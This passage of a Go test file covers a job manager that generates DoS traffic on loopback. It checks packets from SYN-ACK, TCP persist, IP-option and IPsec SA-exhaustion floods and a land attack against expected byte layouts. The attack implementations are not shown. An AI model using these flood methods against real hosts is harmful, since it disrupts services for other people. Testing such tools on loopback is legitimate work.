				t.Fatalf("bad reassembled ICMP Echo Reply: n=%d", n)
			}
			gotReply = true
		}
	}
	if !gotReply {
		cur, _ := m.Status(st.JobID)
		t.Fatalf("no Echo Reply produced from fragmented ICMP request; job=%+v", cur)
	}
	cur = waitJobOK(t, m, st.JobID)
	if cur.RequestsOK == 0 || cur.RequestsErr != 0 || cur.PacketsSent < 3 || cur.BytesSent < 3*84 {
		t.Fatalf("bad ICMP fragment accounting: %+v", cur)
	}
	_, _ = m.Stop(st.JobID)
}

func TestAdvancedRawAndIPSecLoopbackIntegration(t *testing.T) {
	requireRawIntegration(t)
	lo, err := net.InterfaceByName("lo")
	if err != nil {
		t.Fatal(err)
	}
	fd := openLoopbackCapture(t, lo.Index)
	m := NewManager(Limits{MaxConcurrency: 4, MaxDurationSec: 5, MaxJobs: 2})

	cases := []struct {
		name   string
		method string
		opts   map[string]any
		want   func([]byte) bool
	}{
		{"tcp_synack", "tcp_synack_flood", map[string]any{"tcp": map[string]any{"window": float64(4096), "ttl": float64(51), "mss": float64(1400)}, "ipv4": map[string]any{"source": "127.0.0.1"}}, func(ip []byte) bool {
			if ip[9] != 6 || ip[8] != 51 {
				return false
			}
			tcp := ip[20:]
			return tcp[13] == 0x12 && binary.BigEndian.Uint16(tcp[14:16]) == 4096 && tcp[12] == 0x60 && tcp[20] == 2 && tcp[21] == 4 && binary.BigEndian.Uint16(tcp[22:24]) == 1400
		}},
		{"tcp_persist", "tcp_persist_flood", map[string]any{"tcp": map[string]any{"window": float64(0), "ttl": float64(52), "payload_size": float64(1)}, "ipv4": map[string]any{"source": "127.0.0.1"}}, func(ip []byte) bool {
			if ip[9] != 6 || ip[8] != 52 {
				return false
			}
			tcp := ip[20:]
			return tcp[13] == 0x18 && binary.BigEndian.Uint16(tcp[14:16]) == 0 && len(tcp) == 21 && tcp[20] == 'x'
		}},
		{"ip_options", "ip_option_flood", map[string]any{"ipv4": map[string]any{"option_length": float64(40), "ttl": float64(53), "payload_size": float64(16), "source": "127.0.0.1"}}, func(ip []byte) bool {
			return ip[0] == 0x4f && ip[8] == 53 && ip[9] == 17 && len(ip) == 60+8+16 && checksum(ip[:60]) == 0
		}},
		{"land", "land_attack", map[string]any{"land": map[string]any{"port": float64(18084), "ttl": float64(54), "window": float64(4096)}}, func(ip []byte) bool {
			if ip[9] != 6 || ip[8] != 54 || !bytes.Equal(ip[12:16], []byte{127, 0, 0, 1}) || !bytes.Equal(ip[16:20], []byte{127, 0, 0, 1}) {
				return false
			}
			tcp := ip[20:]
			return tcp[13] == 0x02 && binary.BigEndian.Uint16(tcp[0:2]) == 18084 && binary.BigEndian.Uint16(tcp[2:4]) == 18084 && binary.BigEndian.Uint16(tcp[14:16]) == 4096
		}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			st, err := m.Start(context.Background(), JobRequest{Target: "127.0.0.1:18084", Method: tc.method, DurationSec: 2, Concurrency: 1, RatePPS: 20, Options: tc.opts})
			if err != nil {
				t.Fatal(err)
			}
			defer m.Stop(st.JobID)
			frame := captureFrame(t, fd, func(b []byte) bool {
				if len(b) < 14+20 || binary.BigEndian.Uint16(b[12:14]) != 0x0800 {
					return false
				}
				ip := b[14:]
				total := int(binary.BigEndian.Uint16(ip[2:4]))
				if total < 20 || len(ip) < total || checksum(ip[:int(ip[0]&0x0f)*4]) != 0 {
					return false
				}
				ip = ip[:total]
				return tc.want(ip)
			})
			if frame == nil {
				cur, _ := m.Status(st.JobID)
				t.Fatalf("frame not captured: %+v", cur)
			}
			cur := waitJobOK(t, m, st.JobID)
			if cur.RequestsOK == 0 || cur.RequestsErr != 0 || cur.PacketsSent == 0 {
				t.Fatalf("bad accounting: %+v", cur)
			}
			_, _ = m.Stop(st.JobID)
		})
	}

	pc, err := net.ListenUDP("udp4", &net.UDPAddr{IP: net.IPv4(127, 0, 0, 1), Port: 0})
	if err != nil {
		t.Fatal(err)
	}
	defer pc.Close()
	port := pc.LocalAddr().(*net.UDPAddr).Port
	st, err := m.Start(context.Background(), JobRequest{Target: net.JoinHostPort("127.0.0.1", itoa(port)), Method: "ipsec_sa_exhaust", DurationSec: 2, Concurrency: 1, RatePPS: 10, Options: map[string]any{"ipsec": map[string]any{"spi_range": "1-65535", "transform": "aes128-sha256"}}})
	if err != nil {
		t.Fatal(err)
	}
	defer m.Stop(st.JobID)
	_ = pc.SetReadDeadline(time.Now().Add(2 * time.Second))
	buf := make([]byte, 2048)
	n, _, err := pc.ReadFromUDP(buf)
	if err != nil {
		t.Fatal(err)
	}
	if n != 372 || buf[16] != 33 || buf[17] != 0x20 || buf[18] != 34 || buf[19] != 0x08 || binary.BigEndian.Uint32(buf[24:28]) != 372 || bytes.Equal(buf[0:8], make([]byte, 8)) {
		t.Fatalf("bad IKEv2 SA_INIT datagram: len=%d header=%x", n, buf[:28])
	}
	cur := waitJobOK(t, m, st.JobID)
	if cur.RequestsOK == 0 || cur.RequestsErr != 0 || cur.PacketsSent == 0 || cur.ConnectionsOpened != 1 {
		t.Fatalf("bad IPsec accounting: %+v", cur)
	}
	_, _ = m.Stop(st.JobID)
}
